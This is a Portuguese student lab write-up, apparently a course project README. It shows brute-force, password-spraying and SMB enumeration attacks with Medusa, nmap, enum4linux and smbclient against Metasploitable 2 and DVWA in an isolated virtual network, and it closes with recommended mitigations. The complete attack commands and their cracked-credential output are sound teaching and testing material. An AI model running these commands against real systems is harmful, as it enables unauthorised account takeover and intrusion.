# Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

<p>&emsp;Projeto prático desenvolvido para o desafio de código da <strong>DIO</strong>, com o objetivo de simular cenários de ataque de força bruta em ambiente controlado e isolado, utilizando <strong>Kali Linux</strong> e a ferramenta <strong>Medusa</strong>, contra alvos vulneráveis (<strong>Metasploitable 2</strong> e <strong>DVWA</strong>), além de documentar as medidas de prevenção.</p>

> ⚠️ **Aviso legal/ético:** todos os testes deste projeto foram realizados **exclusivamente**
> em máquinas virtuais próprias, em uma rede isolada (host-only), sem qualquer acesso à
> internet ou a sistemas de terceiros. Técnicas de força bruta nunca devem ser aplicadas
> contra sistemas sem autorização explícita.

## Objetivo

- Compreender ataques de força bruta em diferentes serviços (FTP, Web, SMB).
- Utilizar o Kali Linux e o Medusa para auditoria de segurança em ambiente controlado.
- Documentar processos técnicos de forma clara e estruturada.
- Reconhecer vulnerabilidades comuns e propor medidas de mitigação.

## Arquitetura do Laboratório

| Máquina        | Papel                | Sistema            | Rede                |
|----------------|-----------------------|---------------------|----------------------|
| Kali Linux     | Atacante (auditor)    | Kali Linux          | Host-only / Interna |
| Metasploitable 2 | Alvo vulnerável     | Linux (Ubuntu based)| Host-only / Interna |
| DVWA           | Alvo web vulnerável   | App web (PHP/MySQL) | Host-only / Interna |

<p>&emsp;As duas VMs (Kali e Metasploitable 2) foram criadas no <strong>VirtualBox</strong> e conectadas por uma rede <strong>host-only</strong>, garantindo que o tráfego de ataque fique isolado da rede real e da internet.</p>

## 1. Configuração do Ambiente

- [x] VirtualBox 7.2.24 instalado, com as VMs **Kali Linux 2026.3** e **Metasploitable 2**.
- [x] Rede host-only criada e configurada em ambas as VMs (adaptador "VirtualBox Host-Only Ethernet Adapter", rede `192.168.56.0/24`).
- [x] Teste de conectividade entre as VMs (`ping`): 0% de perda de pacotes.
- [x] DVWA configurado (nativo na própria Metasploitable 2, security level ajustado para "low").

**IPs utilizados neste laboratório:**

| Máquina | IP |
|---|---|
| Kali Linux (atacante) | `192.168.56.102` |
| Metasploitable 2 (alvo) | `192.168.56.101` |

```bash
# Descoberta do IP em cada VM
ip a

# Teste de conectividade do Kali até o alvo
ping -c 3 192.168.56.101
```

Resultado do teste de conectividade:

```
PING 192.168.56.101 (192.168.56.101) 56(84) bytes of data.
64 bytes from 192.168.56.101: icmp_seq=1 ttl=64 time=49.8 ms
64 bytes from 192.168.56.101: icmp_seq=2 ttl=64 time=0.963 ms
64 bytes from 192.168.56.101: icmp_seq=3 ttl=64 time=1.08 ms

--- 192.168.56.101 ping statistics ---
3 packets transmitted, 3 received, 0% packet loss, time 2040ms
```

Evidências:
- `images/01-vm-kali-importada.png`: VM do Kali Linux importada no VirtualBox.
- `images/02-vm-metasploitable2-criada.png`: VM da Metasploitable 2 criada, com disco `.vmdk` original anexado.
- `images/03-config-rede-hostonly.png`: Configuração do adaptador de rede host-only.
- `images/04-metasploitable2-ip.png`: IP da Metasploitable 2 (`ip a`).
- `images/05-kali-ping-metasploitable2.png`: Teste de conectividade (ping) do Kali até o alvo.

## 1.1 Varredura de Portas e Serviços (Nmap)

<p>&emsp;Com as duas VMs na mesma rede host-only, foi feita uma varredura de portas e versões de serviço no alvo, para identificar os pontos de entrada disponíveis:</p>

```bash
nmap -sV 192.168.56.101
```

Resultado (resumo das portas relevantes para este desafio):

| Porta | Serviço | Versão |
|---|---|---|
| 21/tcp | ftp | vsftpd 2.3.4 |
| 22/tcp | ssh | OpenSSH 4.7p1 Debian 8ubuntu1 |
| 23/tcp | telnet | Linux telnetd |
| 80/tcp | http | Apache httpd 2.2.8 (Ubuntu) DAV/2 |
| 139/tcp, 445/tcp | netbios-ssn | Samba smbd 3.X - 4.X (workgroup: WORKGROUP) |
| 3306/tcp | mysql | MySQL 5.0.51a-3ubuntu5 |

<p>&emsp;A partir desse mapeamento, os alvos escolhidos para os testes de força bruta foram: <strong>FTP (21)</strong> para o ataque com Medusa, <strong>HTTP (80)</strong> para o formulário de login do DVWA, e <strong>SMB (139/445)</strong> para enumeração e password spraying.</p>

Evidência: `images/06-nmap-scan-alvo.png`

## 2. Criação de Wordlists

<p>&emsp;Wordlists simples foram criadas para simular listas de usuários e senhas comuns, representativas de más práticas (senhas fracas, previsíveis ou reaproveitadas).</p>

<p>&emsp;Arquivos criados na VM Kali, em <code>~/bruteforce/</code> (replicados neste repositório em <code>wordlists/</code>):</p>

```bash
# Wordlist de usuários
printf "msfadmin\nadmin\nuser\nroot\n" > usuarios.txt

# Wordlist de senhas
printf "msfadmin\n123456\npassword\ntoor\nadmin123\n" > senhas.txt
```

> **Nota prática:** evite usar `cat > arquivo << EOF ... EOF` em terminais com
> colagem (paste) de múltiplas linhas: em alguns emuladores de terminal isso
> gera problemas de "bracketed paste" e o heredoc fica travado. Usar `printf`
> ou `echo` em um único comando por linha é mais confiável.

Evidência: `images/08-wordlist-usuarios.png` / `images/09-wordlist-senhas.png`

## 3. Ataque de Força Bruta em FTP

<p>&emsp;Com o serviço FTP (vsftpd 2.3.4) identificado na varredura nmap (porta 21), foi executado o ataque de força bruta com Medusa, combinando as wordlists <code>usuarios.txt</code> e <code>senhas.txt</code>:</p>

```bash
medusa -h 192.168.56.101 -U usuarios.txt -P senhas.txt -M ftp
```

**Resultado observado:**

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

- **Credencial válida encontrada:** `msfadmin` / `msfadmin`.
- Foram testadas 20 combinações (4 usuários × 5 senhas); a credencial correta
  foi identificada já na primeira tentativa de usuário.
- As demais 19 combinações falharam normalmente (comportamento esperado).
- O Medusa concluiu o teste sem bloqueio de conta ou qualquer limitação de
  tentativas por parte do serviço: o que evidencia a ausência de proteção
  contra força bruta nesse FTP (sem rate limiting, sem lockout), reforçando a
  recomendação de mitigação da seção 8.

Evidência: `images/07-medusa-ataque-ftp.png`

## 4. Ataque de Força Bruta em Formulário Web (DVWA)

### 4.1 Preparação do ambiente DVWA

<p>&emsp;A Metasploitable 2 já inclui o DVWA instalado em <code>http://192.168.56.101/dvwa/</code>. Login com as credenciais padrão (<code>admin</code> / <code>password</code>) e ajuste do nível de segurança para <strong>low</strong> em "DVWA Security", necessário para que o módulo de força bruta fique acessível sem proteções adicionais (CSRF token, etc.).</p>

Evidências: `images/18-dvwa-login-inicial.png`, `images/19-dvwa-security-low.png`

### 4.2 Identificação do formulário

<p>&emsp;O DVWA possui um módulo dedicado, chamado <strong>"Brute Force"</strong>, com um formulário de login que envia os dados via <strong>GET</strong>, na URL:</p>

```
http://192.168.56.101/dvwa/vulnerabilities/brute/?username=<user>&password=<pass>&Login=Login
```

<p>&emsp;Testando uma tentativa inválida manualmente, o formulário retorna a mensagem de erro:</p>

```
Username and password incorrect.
```

<p>&emsp;Essa mensagem foi usada como sinal de falha (<code>DENY-SIGNAL</code>) para o Medusa.</p>

Evidência: `images/20-dvwa-brute-force-erro-login.png`

### 4.3 Sessão e cookies

<p>&emsp;Como o DVWA controla acesso por sessão (<code>PHPSESSID</code>) e nível de segurança por cookie (<code>security=low</code>), esses valores foram capturados via DevTools do navegador (Storage → Cookies) e passados manualmente ao Medusa:</p>

Evidência: `images/21-dvwa-cookies-devtools.png`

> **Observação prática:** a sessão do PHP expira por inatividade. Em mais de
> uma tentativa, o ataque falhou com `error code 302` (redirecionamento para
> `login.php`) porque o `PHPSESSID` capturado já havia expirado no servidor.
> A validação foi feita com `curl -i -b "security=low; PHPSESSID=..." <url>`
> antes de cada tentativa, conferindo resposta `200 OK` (sessão válida) em
> vez de `302 Found` (sessão expirada), e disparando o Medusa logo em
> seguida, antes de nova expiração.

### 4.4 Ataque com Medusa

```bash
medusa -h 192.168.56.101 -u admin -P senhas.txt -M web-form \
  -m FORM:"/dvwa/vulnerabilities/brute/" \
  -m FORM-DATA:"get?username=^USER^&password=^PASS^&Login=Login" \
  -m DENY-SIGNAL:"Username and password incorrect" \
  -m CUSTOM-HEADER:"Cookie: security=low; PHPSESSID=<valor_da_sessao>"
```

> A sintaxe exata das opções do módulo `web-form` varia entre versões do
> Medusa. Para conferir as opções da versão instalada: `medusa -M web-form -q`.

**Resultado observado:**

```
ACCOUNT FOUND: [web-form] Host: 192.168.56.101 User: admin Password: msfadmin [SUCCESS]
```

- **Credencial válida encontrada:** `admin` / `msfadmin`, diferente da senha
  padrão "de fábrica" do DVWA (`password`), e sim a senha customizada usada
  em toda a Metasploitable 2 (reforçando o padrão de reuso de senha entre
  serviços observado também no FTP e no SMB).
- A credencial foi encontrada logo na primeira tentativa de senha testada.

Evidência: `images/22-medusa-ataque-dvwa-sucesso.png`

### 4.5 Validação de Acesso

<p>&emsp;A credencial encontrada foi testada manualmente no próprio formulário de login do DVWA:</p>

```
Usuário: admin
Senha: msfadmin
```

<p>&emsp;<strong>Resultado:</strong> "Welcome to the password protected area admin", login realizado com sucesso, confirmando que o resultado do Medusa era um verdadeiro positivo (e não um falso positivo da ferramenta de ataque).</p>

Evidência: `images/23-dvwa-acesso-validado.png`

## 5. Enumeração SMB e Password Spraying

### 5.1 Listagem anônima de compartilhamentos

```bash
smbclient -L //192.168.56.101/ -N
```

<p>&emsp;<strong>Resultado:</strong> <code>Anonymous login successful</code>: o servidor aceitou sessão nula (sem usuário/senha) e listou todos os compartilhamentos disponíveis:</p>

| Sharename | Tipo | Comentário |
|---|---|---|
| print$ | Disk | Printer Drivers |
| tmp | Disk | oh noes! |
| opt | Disk | |
| IPC$ | IPC | IPC Service (Samba 3.0.20-Debian) |
| ADMIN$ | IPC | IPC Service (Samba 3.0.20-Debian) |

> **Observação:** permitir sessão nula (anonymous login) em SMB já é, por si
> só, uma falha de configuração grave: qualquer pessoa na rede consegue
> enumerar compartilhamentos sem nenhuma credencial.

Evidência: `images/10-smbclient-listagem-anonima.png`

### 5.2 Enumeração de usuários (RID cycling)

<p>&emsp;Como a sessão nula foi aceita, foi possível também enumerar as contas de usuário do sistema via <code>enum4linux</code>, sem nenhuma credencial:</p>

```bash
enum4linux -U 192.168.56.101
```

<p>&emsp;<strong>Resultado:</strong> lista completa de usuários do sistema, incluindo a conta <code>msfadmin</code> (RID <code>0xbb8</code>), <code>root</code>, <code>service</code>, <code>ftp</code>, <code>irc</code>, <code>sync</code>, <code>backup</code>, entre outras contas de serviço do Linux.</p>

Evidência: `images/11-enum4linux-usuarios-1.png`, `images/12-enum4linux-usuarios-2.png`, `images/13-enum4linux-usuarios-3.png`

<p>&emsp;A partir dessa lista, foi criada uma wordlist de usuários mais enxuta para o password spraying:</p>

```bash
printf "msfadmin\nroot\nservice\nuser\nftp\nirc\nsync\nbackup\n" > usuarios_smb.txt
```

Evidência: `images/14-wordlist-usuarios-smb.png`

### 5.3 Password Spraying

<p>&emsp;Técnica de <strong>password spraying</strong>: uma única senha testada contra vários usuários (em vez de muitas senhas contra um único usuário), reduzindo o risco de bloqueio de conta por tentativas repetidas no mesmo login.</p>

```bash
medusa -h 192.168.56.101 -U usuarios_smb.txt -p msfadmin -M smbnt
```

**Resultado observado:**

```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

- **Credencial válida encontrada:** `msfadmin` / `msfadmin` (a mesma do FTP,
  reuso de senha entre serviços, outra má prática comum).
- O Medusa reportou acesso permitido ao compartilhamento administrativo
  `ADMIN$`.

Evidência: `images/15-medusa-password-spraying-smb.png`

### 5.4 Validação de Acesso via Smbclient

```bash
smbclient //192.168.56.101/ADMIN$ -U msfadmin%msfadmin
```

<p>&emsp;Resultado: autenticação aceita, porém listagem de arquivos negada (<code>NT_STATUS_NETWORK_ACCESS_DENIED</code>): a credencial é válida para o serviço SMB, mas o compartilhamento <code>ADMIN$</code> tem permissões próprias que impediram a listagem de arquivos nesse caso.</p>

Evidência: `images/16-smbclient-admin-acesso-negado.png`

<p>&emsp;Testando a mesma credencial em outro compartilhamento identificado na listagem anônima (<code>tmp</code>):</p>

```bash
smbclient //192.168.56.101/tmp -U msfadmin%msfadmin
```

```
smb: \> ls
  .                                   D        0  Sat Dec 19 13:48:15 2026
  ..                                 DR        0  Sun May 20 15:36:12 2012
  .ICE-unix                          DH        0  Sat Dec 19 13:09:20 2026
  .X11-unix                          DH        0  Sat Dec 19 13:10:32 2026
  .X0-lock                           HR       11  Sat Dec 19 13:10:32 2026
  4819.jsvc_up                        R        0  Sat Dec 19 13:11:26 2026
```

<p>&emsp;<strong>Acesso validado com sucesso:</strong> a credencial encontrada no password spraying permitiu listar arquivos reais do sistema de arquivos do alvo via SMB, confirmando que o comprometimento é real e não apenas uma falsa indicação da ferramenta de ataque.</p>

Evidência: `images/17-smbclient-tmp-acesso-validado.png`

## 6. Validação de Acesso

Resumo das validações realizadas em cada cenário:

| Cenário | Credencial encontrada | Validação | Evidência |
|---|---|---|---|
| FTP | `msfadmin` / `msfadmin` | Credencial confirmada pelo próprio Medusa (`[SUCCESS]`) | `images/07-medusa-ataque-ftp.png` |
| SMB | `msfadmin` / `msfadmin` | Acesso real a arquivos via `smbclient` no compartilhamento `tmp` | `images/17-smbclient-tmp-acesso-validado.png` |
| DVWA (web) | `admin` / `msfadmin` | Login manual bem-sucedido no formulário, mensagem "Welcome to the password protected area admin" | `images/23-dvwa-acesso-validado.png` |

> **Padrão observado:** a senha `msfadmin` se repete em praticamente todos os
> serviços testados (FTP, SMB, aplicação web). Isso evidencia uma das piores
> práticas de segurança, o **reuso da mesma senha em múltiplos sistemas**: uma
> única credencial vazada ou quebrada compromete toda a infraestrutura.

## 7. Conceitos

<p>&emsp;<strong>Brute force (força bruta):</strong> tentativa sistemática de todas as combinações possíveis de usuário/senha (ou de uma wordlist) até encontrar uma credencial válida.</p>

<p>&emsp;<strong>Password spraying:</strong> variação do brute force em que se testa <strong>uma senha comum</strong> contra <strong>muitos usuários</strong>, em vez de muitas senhas contra um usuário só: reduz o risco de bloqueio de conta por tentativas excessivas no mesmo login.</p>

<p>&emsp;<strong>Dictionary attack (ataque de dicionário):</strong> uso de uma lista pré-definida de senhas prováveis (wordlist), em vez de combinações puramente aleatórias.</p>

## 8. Recomendações de Mitigação

- Política de senhas fortes (tamanho mínimo, complexidade, proibição de senhas comuns).
- Autenticação multifator (MFA) em todos os serviços expostos.
- Bloqueio/atraso progressivo de conta após N tentativas falhas (account lockout).
- Rate limiting e CAPTCHA em formulários de login web.
- Desabilitar ou restringir serviços legados/sem criptografia (FTP, Telnet) por IP/VPN.
- Monitoramento e alertas de logs (SIEM) para múltiplas tentativas de login falhas.
- Segmentação de rede e princípio do menor privilégio para contas de serviço.
- Rotação de credenciais e eliminação de usuários/senhas padrão de fábrica.

## 9. Ferramentas Utilizadas

- **Kali Linux**: distribuição para testes de segurança.
- **Medusa**: ferramenta de força bruta paralela para múltiplos serviços.
- **Nmap**: varredura de portas e identificação de serviços.
- **Metasploitable 2**: máquina intencionalmente vulnerável.
- **DVWA (Damn Vulnerable Web Application)**: aplicação web intencionalmente vulnerável.
- **VirtualBox**: virtualização das VMs em rede host-only isolada.

## 10. Estrutura do Repositório

```
.
├── README.md
├── images/        # capturas de tela organizadas do processo
├── wordlists/      # wordlists de usuários e senhas utilizadas
└── scripts/        # scripts auxiliares (se houver)
```

## 11. Conclusão

<p>&emsp;Antes deste projeto e das aulas de cibersegurança, eu já tinha uma noção superficial de ataque de força bruta, pois havia lido sobre o assunto e cursei Análise e Desenvolvimento de Sistemas, mas nunca tinha implementado nada na prática. Já conhecia a ideia central de testar combinações até encontrar a correta, porém os conceitos de ataque de dicionário e password spraying eu nunca tinha ouvido falar; entendi a diferença entre eles só agora, durante as aulas e a execução deste laboratório. Esse curso também mudou um pouco minha visão sobre senhas fortes: antes eu ficava incomodado em ter que criar senhas tão complexas a ponto de nem eu mesmo conseguir memorizar, mas depois de ver na prática como senhas fracas e repetidas são exploradas, entendi que essa exigência realmente é necessária, mas ainda chata e trabalhosa.</p>

<p>&emsp;Na parte prática, as técnicas de FTP e SMB foram bem tranquilas e interessantes de implementar. Já o ataque ao DVWA apresentou um erro na primeira tentativa, porque o token de sessão (PHPSESSID) havia expirado, mas não chegou a ser um impeditivo, só exigiu mais agilidade e atenção para capturar uma sessão válida antes de rodar o ataque novamente. Um dos pontos que mais me chamou atenção foi perceber como senhas repetidas em diferentes serviços representam um risco real, pois isso abre espaço justamente para ataques como o password spraying, em que o atacante mantém a mesma senha conhecida e varia os usuários, aumentando as chances de acerto sem precisar descobrir senhas diferentes para cada conta.</p>

<p>&emsp;Na configuração do ambiente, tive certa dificuldade ao montar as VMs, nada impeditivo, apenas um processo mais demorado, e me enrolei um pouco na configuração da rede host-only entre Kali e Metasploitable 2. Considero isso normal e parte do processo de aprendizado prático em segurança.</p>

<p>&emsp;Por fim, reforço que todas as técnicas aqui demonstradas foram aplicadas exclusivamente em máquinas virtuais próprias, isoladas em rede host-only, sem acesso à internet. Usar essas mesmas técnicas contra sistemas reais sem autorização explícita é crime (no Brasil, tipificado pela Lei 12.737/2012, a "Lei Carolina Dieckmann", e pelo Marco Civil da Internet, além de poder se enquadrar em invasão de dispositivo informático conforme o Código Penal). O objetivo deste laboratório é exclusivamente educacional: entender como esses ataques funcionam para saber como defender sistemas contra eles.</p>

## Referências

- [Kali Linux (Site Oficial)](https://www.kali.org/)
- [DVWA (Damn Vulnerable Web Application)](https://github.com/digininja/DVWA)
- [Medusa (Documentação)](https://github.com/jmk-foofus/medusa)
- [Nmap (Manual Oficial)](https://nmap.org/book/man.html)
